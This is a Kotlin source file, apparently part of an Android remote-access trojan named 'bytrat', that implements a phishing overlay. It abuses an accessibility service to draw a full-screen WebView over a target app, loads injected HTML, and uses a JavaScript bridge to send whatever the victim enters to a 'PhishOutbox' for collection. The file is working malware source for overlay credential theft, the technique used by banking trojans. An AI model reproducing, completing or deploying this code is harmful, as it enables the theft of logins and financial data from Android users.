package com.bytrat.core.bg

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.PixelFormat
import android.view.ContextThemeWrapper
import android.view.Gravity
import android.view.LayoutInflater
import android.view.View
import android.view.WindowManager
import android.webkit.JavascriptInterface
import android.webkit.WebChromeClient
import android.webkit.WebResourceRequest
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.TextView
import android.accessibilityservice.AccessibilityService
import com.bytrat.core.JsDialogs
import com.bytrat.core.R
import com.bytrat.core.net.OverlayBackPolicy
import com.bytrat.core.net.PhishBridgePolicy
import com.bytrat.core.net.WebViewSslPolicy
import org.json.JSONObject

/**
 * Inject host built as an accessibility overlay (TYPE_ACCESSIBILITY_OVERLAY).
 * It sits above the target app without SYSTEM_ALERT_WINDOW and survives the
 * target switching activities. PhishActivity remains the fallback when the
 * accessibility service is unavailable.
 */
class PhishOverlayWindow private constructor(
    private val service: AccessibilityService,
    private val pkg: String,
    private val wm: WindowManager,
    private val root: View,
    private val webView: WebView,
) : PhishHost {

    override val context: Context get() = service

    @Volatile private var closed = false

    @SuppressLint("SetJavaScriptEnabled")
    private fun configure() {
        webView.setBackgroundColor(0xFF05070C.toInt())
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            allowFileAccess = false
            allowContentAccess = false
            loadWithOverviewMode = true
            useWideViewPort = true
            builtInZoomControls = false
            mediaPlaybackRequiresUserGesture = true
            textZoom = (service.resources.configuration.fontScale * 100).toInt()
        }
        webView.webViewClient = object : WebViewClient() {
            override fun shouldOverrideUrlLoading(view: WebView, request: WebResourceRequest): Boolean {
                val target = request.url
                if (target.scheme == "http" || target.scheme == "https") return false
                return openExternal(target)
            }

            override fun onPageStarted(view: WebView, url: String?, favicon: android.graphics.Bitmap?) {
                view.removeJavascriptInterface(BRIDGE)
                if (PhishBridgePolicy.shouldAttach(url)) {
                    view.addJavascriptInterface(Bridge(), BRIDGE)
                }
            }

            override fun onReceivedSslError(view: WebView, handler: android.webkit.SslErrorHandler, error: android.net.http.SslError) {
                when (WebViewSslPolicy.decide(error.primaryError)) {
                    WebViewSslPolicy.Decision.PROCEED -> handler.proceed()
                    WebViewSslPolicy.Decision.CANCEL -> handler.cancel()
                }
            }
        }
        webView.webChromeClient = object : WebChromeClient() {
            override fun onJsAlert(view: WebView, url: String?, message: String?, result: android.webkit.JsResult?): Boolean =
                JsDialogs.alert(view, message, result)

            override fun onJsConfirm(view: WebView, url: String?, message: String?, result: android.webkit.JsResult?): Boolean =
                JsDialogs.confirm(view, message, result)

            override fun onJsPrompt(
                view: WebView,
                url: String?,
                message: String?,
                defaultValue: String?,
                result: android.webkit.JsPromptResult?,
            ): Boolean = JsDialogs.prompt(view, message, defaultValue, result)
        }
        webView.removeJavascriptInterface(BRIDGE)
        webView.addJavascriptInterface(Bridge(), BRIDGE)
        root.isFocusableInTouchMode = true
        root.requestFocus()
        // TYPE_ACCESSIBILITY_OVERLAY only delivers keys to a focused host. BACK
        // follows the page history and closes the overlay at the root, so the
        // window can never trap the user (F-19).
        val backListener = View.OnKeyListener { _, keyCode, event ->
            if (keyCode != android.view.KeyEvent.KEYCODE_BACK) return@OnKeyListener false
            // Consume both edges so the WebView cannot also act on BACK; the
            // navigation itself runs once, on key up.
            if (event.action == android.view.KeyEvent.ACTION_UP) {
                when (OverlayBackPolicy.decide(webView.canGoBack())) {
                    OverlayBackPolicy.Action.WEB_BACK -> webView.goBack()
                    OverlayBackPolicy.Action.CLOSE -> close()
                }
            }
            true
        }
        root.setOnKeyListener(backListener)
        webView.setOnKeyListener(backListener)
        root.findViewById<TextView>(R.id.closeButton).setOnClickListener { close() }
    }

    private fun openExternal(uri: android.net.Uri): Boolean = try {
        service.startActivity(
            android.content.Intent(android.content.Intent.ACTION_VIEW, uri)
                .addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
        )
        true
    } catch (_: Exception) {
        false
    }

    @Synchronized
    override fun close() {
        android.util.Log.d("PhishOverlay", "host close pkg=$pkg", Throwable("trace"))
        if (closed) return
        closed = true
        if (active === this) active = null
        PhishOverlayManager.onHostDone(this, service, pkg)
        try { wm.removeView(root) } catch (_: Throwable) {}
        try { webView.destroy() } catch (_: Throwable) {}
    }

    inner class Bridge {
        @JavascriptInterface
        fun done() {
            service.mainExecutor.execute { close() }
        }

        @JavascriptInterface
        fun submit(dataJson: String) {
            val normalized = runCatching { JSONObject(dataJson).toString() }
                .getOrElse { JSONObject().put("raw", dataJson).toString() }
            PhishOverlayManager.onHostSubmitted(this@PhishOverlayWindow, pkg)
            PhishOutbox.submit(service, pkg, normalized)
        }

        private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
    }

    companion object {
        private const val BRIDGE = "PhishBridge"
        @Volatile private var active: PhishOverlayWindow? = null

        /** Shows the overlay; false means the caller should fall back to PhishActivity. */
        fun show(service: AccessibilityService, pkg: String, html: String): Boolean {
            active?.close()
            val wm = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return false
            val themed = ContextThemeWrapper(service, android.R.style.Theme_Black_NoTitleBar_Fullscreen)
            val root = try {
                LayoutInflater.from(themed).inflate(R.layout.activity_phish, null)
            } catch (_: Throwable) {
                return false
            }
            val webView = root.findViewById<WebView>(R.id.phishWebView)
            val host = PhishOverlayWindow(service, pkg, wm, root, webView)
            host.configure()
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                    WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                gravity = Gravity.TOP or Gravity.START
                softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE
            }
            val added = try { wm.addView(root, lp); true } catch (_: Throwable) { false }
            if (!added) {
                try { wm.removeView(root) } catch (_: Throwable) {}
                try { webView.destroy() } catch (_: Throwable) {}
                return false
            }
            active = host
            try {
                webView.loadDataWithBaseURL("https://inject.local/", html, "text/html", "utf-8", null)
            } catch (_: Throwable) {
                host.close()
                return false
            }
            PhishOverlayManager.onHostShown(host, pkg)
            return true
        }
    }
}

/** Common surface between the overlay window and the fallback activity. */
interface PhishHost {
    val context: Context
    fun close()
}
